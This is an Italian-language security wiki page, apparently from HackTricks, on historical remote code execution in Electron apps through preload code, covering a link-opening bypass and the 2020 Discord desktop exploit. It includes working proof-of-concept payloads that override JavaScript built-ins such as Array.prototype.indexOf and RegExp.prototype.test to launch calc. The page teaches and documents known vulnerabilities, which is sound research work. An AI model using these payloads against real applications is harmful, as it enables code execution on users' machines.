# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>Electron contextIsolation RCE tramite codice preload

{{#include ../../banners/hacktricks-training.md}}

Si tratta di **catene storiche** in cui il codice preload condivideva intrinseci JavaScript o API con privilegi con contenuti del renderer controllati da un utente malintenzionato. Con l'isolamento del contesto abilitato, preload e pagina si trovano normalmente in realm JavaScript separati, quindi le sostituzioni dei prototipi nella pagina non influiscono automaticamente sugli oggetti preload. Verifica la catena sulla versione esatta di Electron/applicazione e sull'implementazione del bridge.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Esempio 1

Esempio tratto da [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Questo codice apre i link http(s) con il browser predefinito:

![RCE in Electron contextIsolation tramite codice preload - Esempio 1: questo codice apre i link http(s) con il browser predefinito](<../../images/image (768).png>)

Nell'applicazione storica interessata, una navigazione a un file locale, come `file:///C:/Windows/System32/calc.exe`, poteva raggiungere un percorso di avvio del sistema operativo; `SAFE_PROTOCOLS.indexOf` avrebbe dovuto impedirlo.

Pertanto, un utente malintenzionato poteva iniettare questo codice JS tramite XSS o navigazione arbitraria della pagina:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Poiché la chiamata a `SAFE_PROTOCOLS.indexOf` restituisce sempre 1337, l'utente malintenzionato può aggirare la protezione ed eseguire calc. Exploit completo:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Consulta le slide originali per altri modi di eseguire programmi senza richiedere una richiesta di autorizzazione.<sup>[[1]](#references)</sup>

La catena storica di Discord considerava anche il caricamento in stile UNC di `file://127.0.0.1/electron/rce.jar` come un altro possibile percorso di esecuzione; verifica che sia raggiungibile sulla versione esatta di Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Esempio 2: RCE nell'app Discord

Esempio tratto da [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Esaminando gli script preload, ho scoperto che Discord espone alla pagina web la funzione che consente di richiamare alcuni moduli consentiti tramite `DiscordNative.nativeModules.requireModule('MODULE-NAME')`.\
Qui non potevo usare moduli utilizzabili direttamente per ottenere RCE, come il modulo _child_process_ , ma **ho trovato un codice con cui è possibile ottenere RCE sovrascrivendo i metodi integrati di JavaScript** e interferendo con l'esecuzione del modulo esposto.

Di seguito il PoC. Sono riuscito a confermare che l'applicazione **calc** viene **avviata** quando c**hiamo la funzione `getGPUDriverVersions`** definita nel modulo "_discord_utils_" da devTools, mentre **sovrascrivo `RegExp.prototype.test` e `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

La funzione `getGPUDriverVersions` tenta di eseguire il programma usando la libreria "_execa_", come segue:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Di solito _execa_ tenta di eseguire "_nvidia-smi.exe_", specificato nella variabile `nvidiaSmiPath`; tuttavia, a causa della sovrascrittura di `RegExp.prototype.test` e `Array.prototype.join`, **l'argomento viene sostituito con "**_**calc**_**" durante l'elaborazione di _execa**_**interna**.

In particolare, l'argomento viene sostituito influenzando i percorsi di risoluzione dei comandi e di elaborazione degli argomenti nel parser storico `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Electron: sfruttare l'assenza dell'isolamento del contesto - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE nell’app desktop di Discord](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Isolamento del contesto](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [revisione del parser di `node-cross-spawn` e percorsi esatti usati dalla catena (righe 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
